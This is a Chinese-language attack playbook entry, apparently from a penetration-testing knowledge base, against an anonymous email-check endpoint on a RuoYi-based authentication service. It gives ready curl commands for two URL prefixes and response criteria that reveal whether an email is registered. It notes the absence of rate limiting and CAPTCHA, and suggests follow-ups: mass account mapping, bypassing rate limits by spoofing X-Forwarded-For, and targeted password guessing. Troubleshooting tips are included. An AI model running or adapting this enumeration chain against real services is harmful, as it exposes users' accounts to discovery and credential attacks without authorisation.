## 前置条件
- 目标为 RuoYi 系 ad-auth 认证服务，存在 `POST /v1/user/checkEmail` 端点。
- 完全匿名，无需凭据/Cookie/验证码/签名。
- 公网可达 admin 面或 SSO 面入口（注意两个入口的 URL 前缀不同）。

## 请求 / 命令
```bash
# 生产 admin 面（前缀 /api/admin-api/auth/**）
curl -sk -X POST 'https://<admin域>/api/admin-api/auth/v1/user/checkEmail' \
  -H 'Content-Type: application/json' \
  -d '{"loginEmail":"<候选邮箱>"}'

# SSO 面（前缀 /admin-api/auth/**；带 /api 前缀会 Spring 原生 404）
curl -sk -X POST 'https://<sso域>/admin-api/auth/v1/user/checkEmail' \
  -H 'Content-Type: application/json' \
  -d '{"loginEmail":"<候选邮箱>"}'
```

## 判据
1. `HTTP 200 {"code":0,"msg":"操作成功","data":{"isExists":true}}` → 邮箱已注册。
2. `HTTP 200 {"code":0,...,"data":{"isExists":false}}` → 邮箱未注册。
3. isExists 真假分叉成立（非恒定值）= 账号存在性枚举 oracle。
4. 同一邮箱连发 6 次（间隔 0.6s）→ 6/6 HTTP 200 code:0，耗时 0.24~0.40s，全程无 `code:22`/`code:19` 类限流/锁定错误码 = 无频率限制、可无上限批量枚举。
5. DTO 不含 captcha 字段 = 无需 reCAPTCHA 魔法值即可调。

## 价值与后续
- 对门户账号做规模化测绘（判定哪些邮箱已注册）。
- 与 XFF 限流绕过组合，绕过基于源 IP 的限流持续枚举。
- 已注册账号转登录面定向口令验证（登录面枚举见库内 officialadmin 登录 code:26/27/29 条目）。

## 失败常见原因
- 返回 404：前缀不对 —— SSO 面正确前缀是 `/admin-api/auth/**`（带 `/api` 前缀会 Spring 原生 404）；admin 面是 `/api/admin-api/auth/**`。
- 返回 401：该环境在网关/过滤层加了鉴权（与实测环境不同），停止。
- 返回 404 `{"code":6003,"msg":"资源不存在"}`：注册面已关闭或该端点未部署。
- 注意：注册面 `/v2/user/register` 关闭（404 code:6003）不等于 checkEmail 关闭，二者独立，需分别验证。